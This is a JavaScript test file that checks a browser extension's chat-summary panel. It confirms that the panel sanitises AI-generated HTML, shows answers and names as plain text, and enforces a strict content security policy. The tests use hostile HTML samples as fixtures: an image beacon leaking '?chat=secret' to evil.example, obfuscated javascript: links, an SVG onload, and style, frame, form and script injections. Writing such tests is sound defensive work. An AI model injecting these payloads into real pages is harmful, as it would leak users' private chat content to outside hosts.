const test = require('node:test');
const assert = require('node:assert');
const { openPanel, FakeElement } = require('./panel-page');

const ownFields = new Set(Object.keys(new FakeElement('div')));

// What the page really holds: every element with everything set on it, and any text handed to the HTML parser.
const describe = node => {
    if (node.rawHtml !== undefined) return `[PARSED AS HTML: ${node.rawHtml}]`;
    if (node.text !== undefined) return node.text;
    const extras = Object.keys(node).filter(key => !ownFields.has(key)).map(key => ` ${key}=${node[key]}`).join('');
    return `<${node.tagName}${extras}>${node.childNodes.map(describe).join('')}</${node.tagName}>`;
};

async function openGroup({ groupName = 'Family', ...answers } = {}) {
    const panel = openPanel({
        '/health': { status: 'UP' },
        '/auth/status': { ready: true, message: 'Ready', qrCodeAvailable: false },
        '/groups': [{ id: 'g1', name: groupName }],
        '/groups/g1/messages': [],
        ...answers,
    });
    const selector = panel.element('chat-selector');
    await panel.until(() => selector.options.length === 2, 'the group list');
    await panel.until(() => panel.element('summarize-group-button').listeners.click, 'a working summary button');
    selector.value = 'g1';
    selector.selectedIndex = 1;
    await selector.listeners.change();
    return {
        // Clicks a button and returns the content of the reply, which follows the user's own message.
        async reply(buttonId) {
            const chat = panel.element('ai-chat-messages');
            const before = chat.childNodes.length;
            panel.element(buttonId).listeners.click();
            const message = await panel.until(() => chat.childNodes[before + 1], 'a reply');
            return message.childNodes[1].childNodes.map(describe).join('');
        },
        ask(question) {
            panel.element('ai-query-input').value = question;
            return this.reply('ask-question-button');
        },
        userMessage: () => describe(panel.element('ai-chat-messages').childNodes.at(-2).childNodes[1]),
    };
}

const summaryOf = async summary => {
    const group = await openGroup({ '/ai/summarize': { summary } });
    const reply = await group.reply('summarize-group-button');
    assert.ok(reply.startsWith('סיכום עבור Family:\n'), reply);
    return reply.slice('סיכום עבור Family:\n'.length);
};

test('a summary keeps the formatting the prompt asks for', async () => {
    assert.strictEqual(
        await summaryOf('<div><h2>📊 Overview:</h2><p>Tom &amp; <strong>Dana</strong> <em>agreed</em> 1 &lt; 2 &#39;ok&#x27;</p>'
            + '<ul><li><p><a href="https://example.com/a?b=1&amp;c=2" target="_blank">Paper</a></p></li></ul></div>'),
        "<div><h2>📊 Overview:</h2><p>Tom & <strong>Dana</strong> <em>agreed</em> 1 < 2 'ok'</p>"
            + '<ul><li><p><a href=https://example.com/a?b=1&c=2 target=_blank rel=noopener noreferrer>Paper</a></p></li></ul></div>',
    );
});

for (const [name, hostile, shown] of [
    ['an image', '<p>a<img src="https://evil.example/?chat=secret">b</p>', '<p>ab</p>'],
    ['an image with > inside an attribute', '<img alt=">" src="https://evil.example/">x', 'x'],
    ['an unfinished image tag', 'x<img src="https://evil.example/"', 'x<img src="https://evil.example/"'],
    ['attributes on allowed tags', '<p style="background:url(https://evil.example/)" onclick="steal()">x</p>', '<p>x</p>'],
    ['a style sheet', '<style>@import "https://evil.example/";</style><link rel="stylesheet" href="https://evil.example/">', '@import "https://evil.example/";'],
    ['a frame, a form and a script', '<iframe src="https://evil.example/"></iframe><form action="https://evil.example/"><input></form><script>steal()</script>', 'steal()'],
    ['a javascript link', '<a href="javascript:steal()">x</a>', 'x'],
    ['a disguised javascript link', '<a href="java&#115;cript:steal()">x</a><a href=" &#1;javascript:steal()">y</a>', 'xy'],
    ['a data link and a link without a scheme', '<a href="data:text/html,x">x</a><a href="//evil.example/">y</a>', 'xy'],
    ['escaped markup', '&lt;img src=x&gt;', '<img src=x>'],
    ['SVG and upper case', '<SVG ONLOAD="steal()"><IMG SRC="https://evil.example/"></SVG><P>x</P>', '<p>x</p>'],
    ['a comment', 'a<!-- <img src="https://evil.example/"> -->b', 'ab'],
    ['wrongly closed tags', '</div><ul><li>x</ul>y</p>', '<ul><li>x</li></ul>y'],
]) {
    test(`a summary cannot bring ${name}`, async () => {
        assert.strictEqual(await summaryOf(hostile), shown);
    });
}

const image = '<img src="https://evil.example/?chat=secret">';

test('an answer is shown as plain text', async () => {
    const group = await openGroup({ '/ai/ask': { answer: image } });
    assert.strictEqual(await group.ask('Who?'), `תשובה:\n${image}`);
});

test('a group name, a question and an error are shown as plain text', async () => {
    const group = await openGroup({ groupName: image, '/ai/summarize': { summary: 'ok' } });
    assert.strictEqual(await group.reply('summarize-group-button'), `סיכום עבור ${image}:\nok`);
    assert.ok(!group.userMessage().includes('PARSED AS HTML'), group.userMessage());

    // No '/ai/ask' answer: the panel shows the failure.
    assert.match(await group.ask(image), /^שגיאה/);
    assert.ok(!group.userMessage().includes('PARSED AS HTML'), group.userMessage());
});

test('the extension pages may load images, styles, fonts and frames only from the extension itself', () => {
    const policy = require('../../extension/manifest.json').content_security_policy.extension_pages;
    const directives = Object.fromEntries(policy.split(';').map(d => d.trim()).filter(Boolean).map(d => {
        const [name, ...sources] = d.split(/\s+/);
        return [name, sources.join(' ')];
    }));
    assert.strictEqual(directives['default-src'], "'self'");
    assert.strictEqual(directives['img-src'], "'self' data:");
    assert.strictEqual(directives['form-action'], "'none'");
    assert.strictEqual(directives['base-uri'], "'none'");
    const { 'connect-src': connect, ...others } = directives;
    assert.doesNotMatch(Object.values(others).join(' '), /http|\*/);
    assert.deepStrictEqual(connect.split(' '), ["'self'", 'http://localhost:*', 'http://127.0.0.1:*']);
});
